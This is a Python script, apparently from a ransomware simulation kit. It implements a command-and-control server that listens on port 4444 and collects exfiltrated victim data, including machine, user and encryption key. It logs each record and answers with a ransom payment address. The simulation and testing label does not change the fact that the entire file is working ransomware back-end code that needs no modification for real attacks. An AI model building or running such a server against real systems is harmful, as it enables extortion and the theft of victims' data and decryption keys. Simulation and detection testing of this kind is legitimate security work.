# c2_server.py - Simple C2 server for ransomware simulation testing
# Run this script to receive exfiltration data from the simulation

import socket
import json
import datetime

# Configuration
HOST = '0.0.0.0'  # Listen on all interfaces
PORT = 4444       # Same port as C2_PORT in simulate_ransomware.bat

LOG_FILE = 'c2_received_data.log'

def log_data(data, client_addr):
    """Log received data to file and console"""
    timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    print(f"\n{'='*60}")
    print(f"[{timestamp}] RECEIVED EXFILTRATION DATA")
    print(f"{'='*60}")
    print(f"[*] From: {client_addr[0]}:{client_addr[1]}")
    print(f"[*] Size: {len(data)} bytes")
    print(f"[*] Raw Data:\n{data}")

    try:
        json_data = json.loads(data)
        print(f"\n[+] Parsed JSON:")
        print(f"    Victim ID: {json_data.get('victim_id', 'N/A')}")
        print(f"    Computer: {json_data.get('computer', 'N/A')}")
        print(f"    User: {json_data.get('user', 'N/A')}")
        print(f"    Encryption Key: {json_data.get('encryption_key', 'N/A')}")
        print(f"    C2 Server: {json_data.get('c2_server', 'N/A')}")
        print(f"    Timestamp: {json_data.get('timestamp', 'N/A')}")
    except json.JSONDecodeError:
        print(f"[!] Could not parse as JSON")

    print(f"{'='*60}\n")

    # Log to file
    with open(LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(f"[{timestamp}] From {client_addr[0]}:{client_addr[1]}\n")
        f.write(f"{data}\n")
        f.write(f"{'='*60}\n\n")

def start_server():
    """Start the C2 server"""
    print(f"""
╔══════════════════════════════════════════════════════════════╗
║          RANSOMWARE SIMULATION - C2 SERVER                   ║
║          For Testing Purposes Only!                          ║
╠══════════════════════════════════════════════════════════════╣
║  Host: {HOST}                                              ║
║  Port: {PORT}                                               ║
║  Log File: {LOG_FILE}                              ║
╚══════════════════════════════════════════════════════════════╝
""")

    print(f"[*] Starting C2 server on {HOST}:{PORT}...")

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((HOST, PORT))
        server.listen(5)

        print(f"[+] C2 Server listening on {HOST}:{PORT}")
        print(f"[*] Waiting for ransomware connections...")
        print(f"[*] Press Ctrl+C to stop\n")

        while True:
            try:
                client, addr = server.accept()
                print(f"[+] Connection from {addr[0]}:{addr[1]}")

                # Receive data
                data = b""
                while True:
                    chunk = client.recv(4096)
                    if not chunk:
                        break
                    data += chunk

                if data:
                    log_data(data.decode('utf-8', errors='ignore'), addr)

                    # Send response
                    response = json.dumps({
                        "status": "success",
                        "message": "Key received",
                        "payment_address": "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
                    })
                    client.send(response.encode())

                client.close()

            except KeyboardInterrupt:
                print("\n[*] Shutting down C2 server...")
                break
            except Exception as e:
                print(f"[!] Error: {e}")

if __name__ == "__main__":
    start_server()

